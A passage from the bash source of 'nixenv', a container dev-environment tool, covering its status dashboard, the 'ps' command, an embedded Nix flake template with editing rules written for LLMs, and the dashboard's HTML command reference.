    case "$name" in -*|*[!a-zA-Z0-9_-]*) continue;; esac
    pdir="$(project_dir "$name")"; cname="$(container_name "$name")"
    state=absent; started=""
    printf '%s\n' "$all" | grep -qx "$cname" && state=stopped
    if printf '%s\n' "$running" | grep -qx "$cname"; then
      state=running
      started="$("$ENGINE" inspect -f '{{.State.StartedAt}}' "$cname" 2>/dev/null | cut -c1-19 || true)"
    fi
    restricted=false; is_restricted "$name" && restricted=true
    sshp=""; [ -f "$pdir/port" ] && sshp="$(tr -cd '0-9' < "$pdir/port")"
    extra="$(dashboard_extra_params "$name")"
    allowed="$(dashboard_lines "$pdir/allowed_hosts")"
    accept="$(project_accept_from "$name" 2>/dev/null || true)"
    declared="$(dashboard_lines "$pdir/ports")"
    capdirs=""; [ -f "$pdir/capture" ] && [ "$restricted" = true ] && capdirs="$(capture_directions "$name")"
    ndeploy="$(dashboard_lines "$pdir/deploy_hosts" | wc -l | tr -d ' ')"
    if [ -f "$pdir/ssh_hosts" ]; then sshh="$(dashboard_lines "$pdir/ssh_hosts" | json_list)"; else sshh=null; fi

    warns=""; probe=""; hits=""
    if [ "$state" = running ]; then
      probe="$(dashboard_probe "$cname" || true)"
      # Settings fixed at creation that the running container predates (RUN-15).
      w="$(container_needs_recreate "$name" "$([ "$restricted" = true ] && echo 1 || echo 0)" 2>&1 \
            | sed "s/$esc\[[0-9;]*m//g" | sed -n 's/^! //p' || true)"
      [ -n "$w" ] && warns="$warns$w
"
      if [ "$restricted" = true ] && [ "$egress_up" = false ]; then
        warns="${warns}egress proxy not running: this project has no network — @NIXENV@ proxy up
"
      fi
    fi
    if [ "$restricted" = true ]; then
      subnet="$(net_subnet "$(internal_net "$name")" 2>/dev/null || true)"
      hits="$(dashboard_egress_hits "$subnet" || true)"
    fi

    listen_json=""; table_ports=""
    while read -r _k lp lb lproc; do
      [ "$_k" = L ] || continue
      # Loopback-only is often deliberate (a database): shown, not warned about.
      if [ "$lb" = loopback ]; then
        url=""
        table_ports="$table_ports
      $lp  $lproc  (127.0.0.1 only — not reachable through the proxy)"
      else
        url="$(dashboard_url "$name" "$lp")"
        table_ports="$table_ports
      $lp  $lproc  $url"
      fi
      listen_json="$listen_json${listen_json:+,}{\"port\":$lp,\"bind\":$(json_s "$lb"),\"proc\":$(json_s "$lproc"),\"url\":$(json_s "$url")}"
    done <<EOF
$probe
EOF
    svc_json=""; svcs=""
    while read -r _k lp lb; do
      [ "$_k" = S ] || continue
      svc_json="$svc_json${svc_json:+,}{\"name\":$(json_s "$lp"),\"state\":$(json_s "$lb")}"
      case "$lp" in sshd|proxy-relay-*) continue;; esac
      svcs="$svcs $lp:$lb"
      [ "$lb" = run ] || warns="${warns}service '$lp' is $lb — check: @NIXENV@ logs $name
"
    done <<EOF
$probe
EOF
    d_json=""
    while read -r _k lp lb; do
      if [ "$_k" = D ]; then d_json="$d_json${d_json:+,}{\"host\":$(json_s "$lp"),\"count\":$lb}"; fi
    done <<EOF
$hits
EOF

    projs="$projs${projs:+,}
{\"name\":$(json_s "$name"),\"state\":$(json_s "$state"),\"started\":$(json_s "$started"),\
\"restricted\":$restricted,\"ssh_port\":$(json_s "$sshp"),\
\"extra_parameters\":$(printf '%s\n' "$extra" | json_list),\
\"allowed_hosts\":$(printf '%s\n' "$allowed" | json_list),\"ssh_hosts\":$sshh,\
\"accept_from\":$(printf '%s\n' "$accept" | json_list),\"capture\":$(json_s "$capdirs"),\
\"declared_ports\":$(printf '%s\n' "$declared" | json_list),\"deploy_hosts\":${ndeploy:-0},\
\"listening\":[$listen_json],\"services\":[$svc_json],\
\"egress_denied\":[$d_json],\
\"warnings\":$(printf '%s' "${warns//@NIXENV@/nixenv}" | json_list)}"

    table="$table
$(printf '%-22s %-8s %-11s ssh %s' "$name" "$state" "$([ "$restricted" = true ] && echo restricted || echo open)" "${sshp:-—}")"
    if [ "$state" = running ]; then
      [ -n "$table_ports" ] && table="$table$table_ports" || table="$table
      (no port listening yet — a service still starting shows up on the next 'ps')"
      [ -n "$svcs" ] && table="$table
      services:$svcs"
    fi
    if [ -n "$d_json" ]; then
      table="$table
      denied: $(printf '%s\n' "$hits" | awk '$1 == "D" {printf "%s%s×%s", (n++ ? " " : ""), $2, $3}')   (allow: $0 allow $name <host>)"
    fi
    # Commands in warnings: '$0' in the terminal, plain 'nixenv' on the page.
    while IFS= read -r w; do
      [ -n "$w" ] && table="$table
      ! ${w//@NIXENV@/$0}"
    done <<EOF
$warns
EOF
  done

  DASH_JSON="{\"schema\":1,\"generated\":$(json_s "$now"),\"version\":$(json_s "$NIXENV_VERSION"),\
\"prefix\":$(json_s "$CONTAINER_PREFIX"),\"domain\":$(json_s "$PROXY_DOMAIN"),\"https_port\":$(json_s "$PROXY_HTTPS_PORT"),\
\"engine\":$(json_s "$(basename "$ENGINE")"),\"proxy\":{\"running\":$proxy_up,\"serves_dashboard\":$proxy_www,\"tls\":$(json_s "$tls")},\
\"egress\":{\"running\":$egress_up},\"warnings\":$(printf '%s' "${gwarns//@NIXENV@/nixenv}" | json_list),\"projects\":[$projs
]}"
  DASH_TABLE="${table#
}"
  DASH_GWARNS="$gwarns"
}

# Write the dashboard files: the static page (index.html, app.js, style.css)
# and status.json, each via a temp file + mv so Caddy never serves half a file.
# The directory itself is bind-mounted into the proxy: never replace it.
write_dashboard() {
  dashboard_scan
  mkdir -p "$DASHBOARD_DIR"
  dashboard_html  > "$DASHBOARD_DIR/.index.html.tmp"  && mv -f "$DASHBOARD_DIR/.index.html.tmp"  "$DASHBOARD_DIR/index.html"
  dashboard_css   > "$DASHBOARD_DIR/.style.css.tmp"   && mv -f "$DASHBOARD_DIR/.style.css.tmp"   "$DASHBOARD_DIR/style.css"
  dashboard_js    > "$DASHBOARD_DIR/.app.js.tmp"      && mv -f "$DASHBOARD_DIR/.app.js.tmp"      "$DASHBOARD_DIR/app.js"
  printf '%s\n' "$DASH_JSON" > "$DASHBOARD_DIR/.status.json.tmp" \
    && mv -f "$DASHBOARD_DIR/.status.json.tmp" "$DASHBOARD_DIR/status.json"
}

# Refresh after a lifecycle command. Best effort and silent: the page must
# never make 'run'/'stop'/'proxy up' fail. DASHBOARD_REFRESH=0 skips it (set
# by callers that refresh once themselves afterwards).
dashboard_refresh() {
  [ "${DASHBOARD_REFRESH:-1}" = 1 ] || return 0
  ( write_dashboard ) >/dev/null 2>&1 || true
}

# A container that just started is not serving yet: setup hooks (composer,
# npm, a first database init) and runit services take seconds to minutes to
# listen. So 'run' also leaves ONE detached refresher behind that rescans at
# each delay of NIXENV_DASHBOARD_DELAYS (seconds since start; empty = off)
# and then exits. A newer one supersedes it through a token file — no kill,
# so a recycled pid can never be hit.
DASHBOARD_DELAYS="${NIXENV_DASHBOARD_DELAYS-10 30 90}"
dashboard_refresh_later() {
  [ "${DASHBOARD_REFRESH:-1}" = 1 ] && [ -n "$DASHBOARD_DELAYS" ] || return 0
  local tokf="$PROXY_DIR/.dashboard-refresh" token
  mkdir -p "$PROXY_DIR" || return 0
  token="$$-$RANDOM-$(date +%s)"
  printf '%s\n' "$token" > "$tokf" 2>/dev/null || return 0
  (
    trap '' HUP          # outlive the terminal 'run' was typed in
    prev=0
    for t in $DASHBOARD_DELAYS; do
      case "$t" in ""|*[!0-9]*) continue;; esac
      [ "$t" -gt "$prev" ] || continue
      sleep $((t - prev)); prev=$t
      [ "$(cat "$tokf" 2>/dev/null)" = "$token" ] || exit 0   # superseded
      ( write_dashboard ) || true
    done
    [ "$(cat "$tokf" 2>/dev/null)" = "$token" ] && rm -f "$tokf"
    exit 0
  ) </dev/null >/dev/null 2>&1 &
}

# Does the running proxy serve the dashboard? Only one created with the /www
# mount does (fixed at creation). An older one answers the bare domain with an
# EMPTY 200 (no matching site), which looks like a blank page.
proxy_serves_dashboard() {
  "$ENGINE" inspect -f '{{range .Mounts}}{{.Destination}} {{end}}' "$PROXY_NAME" 2>/dev/null \
    | tr ' ' '\n' | grep -qx /www
}

dashboard_page_url() {
  local sfx=""
  [ "$PROXY_HTTPS_PORT" = 443 ] || sfx=":$PROXY_HTTPS_PORT"
  printf 'https://%s%s/' "$PROXY_DOMAIN" "$sfx"
}

# The dashboard scrolled to (and highlighting) one project's card.
dashboard_project_url() { printf '%s#project-%s' "$(dashboard_page_url)" "$1"; }

cmd_ps() {
  require_engine
  local mode=table every=5
  while [ $# -gt 0 ]; do
    case "$1" in
      --json) mode=json;;
      --watch) mode=watch
        case "${2:-}" in ""|-*) ;; *) every="$2"; shift;; esac;;
      --watch=*) mode=watch; every="${1#--watch=}";;
      *) die "usage: $0 ps [--json] [--watch [seconds]]";;
    esac
    shift
  done
  case "$every" in ""|*[!0-9]*|0) die "--watch needs a whole number of seconds (got '$every')";; esac

  case "$mode" in
    json)
      write_dashboard
      printf '%s\n' "$DASH_JSON"
      ;;
    table)
      write_dashboard
      dashboard_print
      ;;
    watch)
      while :; do
        write_dashboard
        [ -t 1 ] && printf '\033[H\033[2J'
        dashboard_print
        echo "   refreshing every ${every}s — Ctrl-C to stop"
        sleep "$every"
      done
      ;;
  esac
}

dashboard_print() {
  if [ -n "$DASH_TABLE" ]; then
    printf '%s\n' "$DASH_TABLE"
  else
    warn "No projects yet — create one with '$0 init <project>'"
  fi
  local w
  while IFS= read -r w; do [ -n "$w" ] && warn "${w//@NIXENV@/$0}"; done <<EOF
$DASH_GWARNS
EOF
  echo "   dashboard: $(dashboard_page_url)   (refreshed by ps, run, stop, proxy up/reload)"
}

# The dashboard page: static files, the same design as docs/index.html (paper
# by day, blueprint by night). All data comes from status.json and is rendered
# with textContent only — never innerHTML — under a CSP that allows no inline
# script (Caddy sets it). Read-only on purpose: no buttons that DO anything,
# since any web page you visit can send requests to $PROXY_DOMAIN.
# Escape text for an HTML element body (& first).
html_escape() { sed -e 's/&/\&amp;/g' -e 's/</\&lt;/g' -e 's/>/\&gt;/g'; }

# The model project flake the dashboard's "New project" section shows. A COPY
# of templates/flake.nix (nixenv.sh is self-contained, CORE-01). TPL-14: the two
# MUST stay identical — edit both in the same commit; a unit test enforces it.
dashboard_model_flake() {
  cat <<'NIXENV_MODEL_FLAKE'
# =============================================================================
# Per-project flake template (for use INSIDE a project's git repository)
# =============================================================================
# WHAT THIS FILE IS
# -----------------
# Copy this file to the root of a project repo as `flake.nix`. It declares the
# EXTRA tooling that THIS project needs, on top of a shared base toolchain.
#
# It is consumed by `nixenv` (the local container dev-environment tool):
#
#   nixenv build <project>          # builds this flake into the project's profile
#   nixenv init <project> <url> --build
#
# HOW NIXENV USES IT (important context for an LLM editing this file)
# ------------------------------------------------------------------
#   * Every project container already has a SHARED base toolchain on PATH:
#     shell, editor and CLI tools (git, zsh, neovim, ripgrep, fd, jq, curl,
#     zmx, the Claude CLI, …). It has NO language runtime: no Node, PHP,
#     Python, Go, Rust or Ruby, no package manager (composer, uv) and no
#     language server that needs one. Declare the runtime THIS project needs
#     here, together with its language server.
#   * `nixenv build <project>` extracts THIS `flake.nix` (and `flake.lock`) from
#     the project's code volume, then runs roughly:
#         nix build path:/flake#default
#         nix-env --profile /nix/var/nix/profiles/proj-<project> --set <result>
#     i.e. it builds the output attribute `packages.<system>.default`, and
#     only once that succeeds switches the project's profile to it.
#   * That per-project profile is mounted read-only and put on PATH *ahead of*
#     the base profile, so the container sees: base tools ∪ these extras, and an
#     entry here can SHADOW a base tool (e.g. pin a different Node version).
#   * Everything is built into ONE shared Nix store, so any package that already
#     exists (from the base or another project) is reused, not rebuilt.
#
# RULES / CONSTRAINTS (an LLM must respect these)
# -----------------------------------------------
#   1. The default output MUST be `packages.<system>.default` and MUST be a
#      single derivation that yields a `bin/` (a `pkgs.buildEnv` is ideal).
#      (The attribute name can be changed via the env var PROJECT_ATTR, but
#      `default` is the convention — keep it unless told otherwise.)
#   2. Pin `nixpkgs` to the SAME channel the base uses (currently
#      `nixos-26.11`). Matching it means packages are shared in the store and
#      versions stay consistent. A different pin still works but downloads a
#      second nixpkgs and dedupes less.
#   3. Only the flake files (`flake.nix` + `flake.lock`) are extracted from the
#      repo at build time. Therefore this flake MUST be self-contained: do NOT
#      reference other local files in the repo (no `./overlays/x.nix`, no
#      `src = ./.`, no building the project itself). Declare DEPENDENCIES only.
#      (A flake that needs files next to it lives in a subfolder built with
#      `nixenv build <project> --dir=<subfolder>`, which copies that folder.)
#   4. Target Linux systems only — the build runs inside a Linux container.
#   5. Commit `flake.lock` for reproducible builds. If the repo has none, the
#      first `nixenv build` writes the one it generated next to this file.
#   6. Services and hooks ship as FILES in the profile (`writeTextDir`), see
#      `svExample` and `startupHook` below; never write them from a hook.
#
# This flake is also a normal flake: developers can use it directly on a host
# with Nix via `nix build` / `nix develop` (see the devShell at the bottom).
# =============================================================================

{
  description = "Project-specific dev dependencies (layered on the nixenv base toolchain)";

  inputs = {
    # Keep this pin equal to the nixenv base toolchain (nixos-26.11) so the
    # shared Nix store is reused and tool versions line up.
    nixpkgs.url = "github:NixOS/nixpkgs/nixos-26.11";

    # OPTIONAL: a second input for bleeding-edge tools not yet in the stable
    # channel. Uncomment and use `unstable.<pkg>` in `paths` below if needed.
    # nixpkgs-unstable.url = "github:NixOS/nixpkgs/nixos-unstable";
  };

  outputs = { self, nixpkgs, ... }:
    let
      # Containers run on Linux; cover both common CPU arches so the flake
      # builds whether the host is x86_64 or Apple-silicon/ARM.
      systems = [ "x86_64-linux" "aarch64-linux" ];
      forAllSystems = nixpkgs.lib.genAttrs systems;

      # Per-system nixpkgs instance. Free software only; to use an unfree
      # package, allow it BY NAME so nothing else unfree slips in:
      #   config.allowUnfreePredicate = p:
      #     builtins.elem (nixpkgs.lib.getName p) [ "terraform" ];
      pkgsFor = system: import nixpkgs { inherit system; };
    in
    {
      # -----------------------------------------------------------------------
      # packages.<system>.default — THIS is what `nixenv build <project>`
      # installs into the project's profile. It must produce a `bin/`.
      #
      # `buildEnv` merges several packages into a single environment whose `bin`
      # is what ends up on PATH. Add the project's extra tools to `paths`.
      # Remember: base tools are already available — list only what's missing or
      # what you want to pin to a specific version.
      # -----------------------------------------------------------------------
      packages = forAllSystems (system:
        let
          pkgs = pkgsFor system;

          # --- Custom /etc/hosts entries (optional) ---------------------------
          # nixenv merges a file shipped by this profile at etc/hosts.extra into
          # the container's /etc/hosts on every start. Declare the entries here in
          # native /etc/hosts format ("<ip><TAB or spaces><name>"), one per line.
          # `writeTextDir` produces a derivation containing exactly
          # $out/etc/hosts.extra, which buildEnv (below) merges into the profile.
          # These are EXAMPLES: replace them, then enable `hostsExtra` in `paths`.
          hostsExtra = pkgs.writeTextDir "etc/hosts.extra" ''
            10.0.0.5      db
            10.0.0.6      cache.internal
            127.0.0.1     api.local
          '';

          # --- Startup hook (optional) ----------------------------------------
          # DECLARED here at build time, EXECUTED at container start: nixenv
          # SOURCES etc/nixenv-hooks.sh from this profile before the project's
          # services start (sshd is already up, so a failing hook never locks
          # you out; see ~/.nixenv-hooks.status). This is the only way to run project code at
          # startup — a Nix build is sandboxed to its own $out and can never
          # write $HOME. The hook runs in the real container, as the app user,
          # with this profile already first on PATH.
          # Handy variables: $SVROOT ($HOME/.nixenv-sv), $NIXENV_APP_MOUNT,
          # $NIXENV_PROJECT, $NIXENV_EXTRA_PROFILE.
          # Use it for first-run setup (create project files, seed a database),
          # guarded by a marker so restarts stay instant. Services are NOT
          # created here: declare them as files (`svExample` below).
          #
          # The FUNCTION form lets a repo/home hook override it (last definition
          # wins) and can `return`; an `exit` at top level skips every later
          # hook and is reported as a failure. Enable it in `paths` below.
          startupHook = pkgs.writeTextDir "etc/nixenv-hooks.sh" ''
            nixenv_pre_ssh_start() {
              marker="''${NIXENV_APP_MOUNT:-/app}/.nixenv/.setup-done"
              [ -e "$marker" ] && return 0
              echo "first start: replace this with the project's setup" &&
                mkdir -p "$(dirname "$marker")" && touch "$marker"
            }
          '';

          # --- A service (optional) --------------------------------------------
          # nixenv copies sv/<name>/run from this profile into $SVROOT at every
          # start and supervises it with runit. The script must exec a
          # FOREGROUND process; exiting makes runit restart it (sleep first when
          # waiting for a dependency). Enable it in `paths` below.
          svExample = pkgs.writeTextDir "sv/example/run" ''
            #!/bin/sh
            exec ${pkgs.python3}/bin/python3 -m http.server 8000 --bind 0.0.0.0
          '';
        in {
          default = pkgs.buildEnv {
            name = "project-deps";

            # Pull in man pages too (skip "doc" — some packages fail to build it).
            extraOutputsToInstall = [ "man" ];

            # >>> EDIT THIS LIST <<<  — the project's extra dependencies.
            # These are EXAMPLES; replace with what your project actually needs.
            paths = with pkgs; [
              # --- The project's language runtime (the base has none) ---
              # nodejs_22            # + typescript-language-server for the editor
              # php83                # + php83Packages.composer

              # --- Example: databases / infra clients ---
              # postgresql_16        # provides psql, pg_dump, …
              # redis                # redis-cli
              # awscli2
              # terraform
              # kubectl

              # --- Example: project build tools / linters ---
              # gnumake
              # shellcheck
              # hadolint

              # --- Example: a process supervisor to run at container startup ---
              # python3Packages.supervisor   # provides `supervisord` / `supervisorctl`
              #   (see "RUNNING SERVICES AT STARTUP" at the bottom of this file)

              # A harmless placeholder so the env is non-empty and builds even
              # before you add anything. Remove once you add real deps.
              pkgs.hello

              # --- Optional pieces declared above: uncomment to ship them ---
              # hostsExtra           # etc/hosts.extra, merged into /etc/hosts
              # startupHook          # etc/nixenv-hooks.sh, run at every start
              # svExample            # sv/example/run, a supervised service

              # --- Example using the optional unstable input (see inputs above) ---
              # unstable.some-bleeding-edge-tool
            ];
          };
        });

      # -----------------------------------------------------------------------
      # devShells.default — OPTIONAL, for developers running this flake directly
      # on a host with Nix (`nix develop`). nixenv does NOT use this; it only
      # installs `packages.<system>.default`. Kept in sync for convenience.
      # -----------------------------------------------------------------------
      devShells = forAllSystems (system:
        let pkgs = pkgsFor system;
        in {
          default = pkgs.mkShell {
            packages = [ self.packages.${system}.default ];
          };
        });
    };
}

# =============================================================================
# RUNNING SERVICES AT STARTUP (runit) — e.g. supervisord
# =============================================================================
# This flake only puts tools on PATH. To actually RUN a process when the project
# container starts, add a runit service to your repo. nixenv supervises sshd via
# `runit`, and at boot it picks up any service you define at:
#
#     <repo>/.nixenv/sv/<name>/run        (an executable shell script)
#
# Each `run` must exec a FOREGROUND (non-daemonising) process — runit restarts it
# if it exits. The service runs as your container user, with this flake's tools
# (and the base toolchain) on PATH.
#
# ── Example: run supervisord ────────────────────────────────────────────────
# 1. Add the package above:   python3Packages.supervisor
# 2. Create an executable run script in the repo:
#
#      mkdir -p .nixenv/sv/supervisord
#      cat > .nixenv/sv/supervisord/run <<'SH'
#      #!/bin/sh
#      exec supervisord -n -c /app/supervisord.conf
#      SH
#      chmod +x .nixenv/sv/supervisord/run
#
#    (`-n` keeps supervisord in the foreground so runit can supervise it.)
# 3. Commit your supervisord.conf at the repo root (it's mounted at /app).
# 4. Build + (re)start the project:
#
#      nixenv build <project>      # so `supervisord` is on PATH
#      nixenv stop <project> && nixenv start <project>
#
# Then `supervisorctl` (also on PATH) manages your supervisord-defined processes.
# Add more services the same way: one <repo>/.nixenv/sv/<name>/run per service.
#
# ── Alternative: declare the service in THIS flake ──────────────────────────
# Ship the run script in the profile with `pkgs.writeTextDir "sv/<name>/run"`
# (`svExample` above) and add it to `paths`: nixenv copies every sv/<name>/run
# from this profile into ~/.nixenv-sv at each start, before the repo's own
# .nixenv/sv (which wins on a name clash). Don't write services from the
# startup hook: a heredoc inside a Nix indented string breaks as soon as the
# indentation shifts, and the hook then fails silently.
# =============================================================================

# =============================================================================
# PER-PROJECT HOME OVERRIDES (<repo>/.nixenv/home/)
# =============================================================================
# The container's home (dotfiles: nvim, zsh, git, ssh config) comes from a
# shared skeleton baked into nixenv. To customise it FOR THIS PROJECT, commit
# files under <repo>/.nixenv/home/ mirroring their path in $HOME, e.g.:
#
#     .nixenv/home/.config/nvim/lua/plugins/extra.lua
#     .nixenv/home/.zshrc                    # replaces the shared .zshrc
#
# Apply them into the project's home volume with:
#
#     nixenv sync-home <project>
#
# sync-home lays down the shared skeleton first, then these overrides on top
# (yours win). It backs up any file it overwrites to
# ~/.nixenv/home-backups/<timestamp> in the volume, and never touches installed
# nvim plugins, shell history, or your git credentials. Re-run it whenever you
# change these files or nixenv ships new defaults.
# =============================================================================

# =============================================================================
# CUSTOM /etc/hosts ENTRIES (declared in this flake — see `hostsExtra` above)
# =============================================================================
# The container's /etc/hosts is non-root and engine-managed, so you can't edit it
# in place. Instead nixenv rebuilds it at every container start from base entries
# plus a file this flake ships in its profile: etc/hosts.extra.
#
# Declare the entries with `pkgs.writeTextDir "etc/hosts.extra" ''…''` (native
# /etc/hosts format) and add the result to `buildEnv.paths` — both already shown
# above. Then build + restart to apply:
#
#     nixenv build <project>
#     nixenv stop <project> && nixenv start <project>
#     getent hosts db          # -> 10.0.0.5  db
#
# Precedence: base localhost lines + "127.0.1.1 <hostname>", then this flake's
# etc/hosts.extra, then the host-side ~/.nixenv/projects/<project>/hosts.extra
# (a local-only override you can also manage with `nixenv host <project> …`).
# Committing the entries here keeps them versioned and shared with your team.
# =============================================================================
NIXENV_MODEL_FLAKE
}

dashboard_html() {
  cat <<'NIXENV_DASHBOARD_HTML'
<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>nixenv projects</title>
<meta name="description" content="Running nixenv projects, their open ports and egress settings.">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 32 32'%3E%3Crect x='3' y='3' width='26' height='26' fill='none' stroke='%231d4ed8' stroke-width='3'/%3E%3Ccircle cx='16' cy='16' r='5' fill='%231d4ed8'/%3E%3C/svg%3E">
<link rel="stylesheet" href="style.css">
<script src="app.js" defer></script>
</head>
<body>
<header class="frame">
  <div class="sheet">
    <div class="cell brand"><span>project</span><b>nixenv</b></div>
    <div class="cell"><span>rev</span><b id="rev">—</b></div>
    <div class="cell"><span>engine</span><b id="engine">—</b></div>
    <div class="cell"><span>surveyed</span><b id="generated">—</b></div>
    <nav>
      <a href="#projects">Projects</a>
      <a href="#commands">Commands</a>
      <a href="#new-project">New project</a>
      <input id="filter" type="search" placeholder="filter projects" aria-label="Filter projects" autocomplete="off">
      <button class="toggle" id="sheetToggle" type="button" aria-label="Switch between paper and blueprint">Blueprint</button>
    </nav>
  </div>
</header>

<main class="sheet">
  <div class="hero">
    <span class="eyebrow">nixenv · local dashboard</span>
    <h1>What runs <em>where</em>.</h1>
    <p class="lede">Every project on this machine: whether it is running, the ports
      its services <strong>really listen on</strong> (with their
      <code>https://&lt;project&gt;-&lt;port&gt;</code> links), and the hosts it is
      allowed to reach. Updated when you start or stop a project, or run
      <code>nixenv ps</code>. Read-only: nothing on this page can change your projects.</p>
  </div>

  <div class="strip" id="strip" aria-live="polite"></div>
  <div id="globalNotes"></div>

  <section id="projects">
    <div class="sec-head">
      <div class="sec-no">01 · Rooms</div>
      <div>
        <h2>Projects</h2>
        <p>Running projects first. Each card's <b>survey</b> lists its allowlist,
          peers, capture, ssh port and extra engine parameters.</p>
      </div>
    </div>
    <div class="rooms" id="rooms"><p class="empty">Loading status.json…</p></div>
  </section>

  <section id="commands">
    <div class="sec-head">
      <div class="sec-no">02 · Commands</div>
      <div>
        <h2>Command reference</h2>
        <p>Run them on the host, as <code>nixenv &lt;command&gt;</code> (from a clone:
          <code>./nixenv.sh</code>). Most changes apply when a project is next
          started; <code>nixenv --help</code> has the full reference.</p>
      </div>
    </div>
    <div class="ref-group">
      <h3>Projects</h3>
      <table class="ref">
        <thead><tr><th>command</th><th>what it does</th><th>example</th></tr></thead>
        <tbody>
          <tr><td>init &lt;project&gt; [git-url]<span class="opt">--branch=&lt;name&gt;  --template=&lt;name|url|path&gt;  --build  --unrestricted  --allow=host,…  --app-path=/path  --yes  --force</span></td><td>Create a project. Clones git-url if given; its forge host is allowed automatically.</td><td><pre class="ex">nixenv init shop git@github.com:me/shop.git
nixenv init blog --template=wordpress --yes</pre></td></tr>
          <tr><td>start &lt;project&gt;<span class="opt">alias: run</span></td><td>Start the project as a background service; prints its ssh port.</td><td><pre class="ex">nixenv start shop</pre></td></tr>
          <tr><td>up &lt;project&gt;</td><td>Build the project&#x27;s flake if needed, then start it.</td><td><pre class="ex">nixenv up shop</pre></td></tr>
          <tr><td>ssh &lt;project&gt;<span class="opt">with ssh-config: ssh &lt;project&gt; is a plain shell, ssh &lt;project&gt;.&lt;session&gt; re-attaches a zmx session</span></td><td>SSH into the running project (starts it if needed).</td><td><pre class="ex">nixenv ssh shop
ssh shop.api</pre></td></tr>
          <tr><td>shell &lt;project&gt;</td><td>Interactive zsh through the engine&#x27;s exec — no ssh key needed.</td><td><pre class="ex">nixenv shell shop</pre></td></tr>
          <tr><td>ps<span class="opt">--json  --watch [N]</span></td><td>What runs where: listening ports, proxy URLs, services, egress. Rewrites this page.</td><td><pre class="ex">nixenv ps
nixenv ps --watch 30</pre></td></tr>
          <tr><td>projects</td><td>List projects with their ssh port and state.</td><td><pre class="ex">nixenv projects</pre></td></tr>
          <tr><td>logs &lt;project&gt;</td><td>Follow the project container&#x27;s logs.</td><td><pre class="ex">nixenv logs shop</pre></td></tr>
          <tr><td>stop [&lt;project&gt;]</td><td>Stop and remove the container. No argument: every nixenv container. Volumes are kept.</td><td><pre class="ex">nixenv stop shop
nixenv stop</pre></td></tr>
          <tr><td>sync-home &lt;project&gt;</td><td>Refresh dotfiles in the existing home volume (backs up what it replaces).</td><td><pre class="ex">nixenv sync-home shop</pre></td></tr>
          <tr><td>delete &lt;project&gt;<span class="opt">alias: rm</span></td><td>Permanently remove a project: container, volumes, settings. Shows the commands and asks first.</td><td><pre class="ex">nixenv delete shop</pre></td></tr>
        </tbody>
      </table>
    </div>
    <div class="ref-group">
      <h3>Ports, proxy and egress</h3>
      <table class="ref">
        <thead><tr><th>command</th><th>what it does</th><th>example</th></tr></thead>
        <tbody>
          <tr><td>expose &lt;project&gt; &lt;port&gt;…<span class="opt">N  or  host:container</span></td><td>Publish extra ports on 127.0.0.1 (stored in &lt;project&gt;/ports); restarts the project.</td><td><pre class="ex">nixenv expose shop 8080 3000:3000</pre></td></tr>
          <tr><td>limits &lt;project&gt; [memory=…] [cpus=…]<span class="opt">off  removes them</span></td><td>Memory and CPU limits for the container (stored in &lt;project&gt;/limits); restarts the project.</td><td><pre class="ex">nixenv limits shop memory=4g cpus=2</pre></td></tr>
          <tr><td>host &lt;project&gt; &lt;name:ip&gt;…</td><td>Add /etc/hosts entries (stored in &lt;project&gt;/hosts.extra).</td><td><pre class="ex">nixenv host shop shop-8000.nixenv.localhost:127.0.0.1</pre></td></tr>
          <tr><td>proxy [action]<span class="opt">up  reload  stop  status  logs [egress]  renew  remove-cert</span></td><td>The shared HTTPS proxy: https://&lt;project&gt;-&lt;port&gt;.nixenv.localhost/ and this page.</td><td><pre class="ex">nixenv proxy up
nixenv proxy reload</pre></td></tr>
          <tr><td>restrict &lt;project&gt; [on|off]</td><td>Egress restriction — on by default: only hosts in allowed_hosts are reachable.</td><td><pre class="ex">nixenv restrict shop off</pre></td></tr>
          <tr><td>allow &lt;project&gt; &lt;host&gt;…<span class="opt">*.example.com = its subdomains; a bare name is exact</span></td><td>Allow egress host(s); reloads squid without a restart.</td><td><pre class="ex">nixenv allow shop registry.npmjs.org</pre></td></tr>
          <tr><td>egress &lt;project&gt; [-f]<span class="opt">-f  follow live</span></td><td>Allowed vs denied egress hosts from the squid log.</td><td><pre class="ex">nixenv egress shop -f</pre></td></tr>
          <tr><td>capture &lt;project&gt; [action]<span class="opt">on [egress|ingress]  off  untrust  status  web  log [-f]  tui  har &lt;file&gt;  clear</span></td><td>Record a restricted project&#x27;s HTTP(S) traffic with mitmproxy, behind squid.</td><td><pre class="ex">nixenv capture shop on
nixenv capture shop web</pre></td></tr>
          <tr><td>ssh-config [--install]<span class="opt">--install</span></td><td>Add the Include that makes ssh &lt;project&gt; work from your shell.</td><td><pre class="ex">nixenv ssh-config --install</pre></td></tr>
          <tr><td>ssh-config --remote[=&lt;alias&gt;]<span class="opt">--remote=off turns it off</span></td><td>Let another machine ssh into the projects: they accept the keys that log in to this host, and it prints the block for that machine&#39;s ~/.ssh/config (ssh &lt;alias&gt;.&lt;project&gt; jumps through this host, which keeps the ports and host keys).</td><td><pre class="ex">nixenv ssh-config --remote=devbox</pre></td></tr>
        </tbody>
      </table>
    </div>
    <div class="ref-group">
      <h3>Deploy and data</h3>
      <table class="ref">
        <thead><tr><th>command</th><th>what it does</th><th>example</th></tr></thead>
        <tbody>
          <tr><td>deploy &lt;project&gt; [-- &lt;command&gt;…]<span class="opt">--agent=&lt;socket&gt;  --no-agent  ·  allow &lt;host&gt;…  hosts  log [-f]  stop</span></td><td>A throwaway container with your ssh agent forwarded (never into the dev container).</td><td><pre class="ex">nixenv deploy shop
nixenv deploy shop -- ansible-playbook site.yml</pre></td></tr>
          <tr><td>export &lt;project&gt; [file]<span class="opt">--with-home  --force</span></td><td>Archive the project: code, databases and settings (not the Nix store).</td><td><pre class="ex">nixenv export shop shop.tar</pre></td></tr>
          <tr><td>import &lt;file&gt; [new-name]<span class="opt">--force  --yes</span></td><td>Restore an archive; settings that change how it runs ask first.</td><td><pre class="ex">nixenv import shop.tar shop2</pre></td></tr>
        </tbody>
      </table>
    </div>
    <div class="ref-group">
      <h3>Toolchain and housekeeping</h3>
      <table class="ref">
        <thead><tr><th>command</th><th>what it does</th><th>example</th></tr></thead>
        <tbody>
          <tr><td>build [&lt;project&gt;]<span class="opt">--dir=&lt;path&gt;  (remembered; --dir= clears it)</span></td><td>No project: build the shared toolchain. With one: build its own flake on top.</td><td><pre class="ex">nixenv build
nixenv build shop --dir=nix</pre></td></tr>
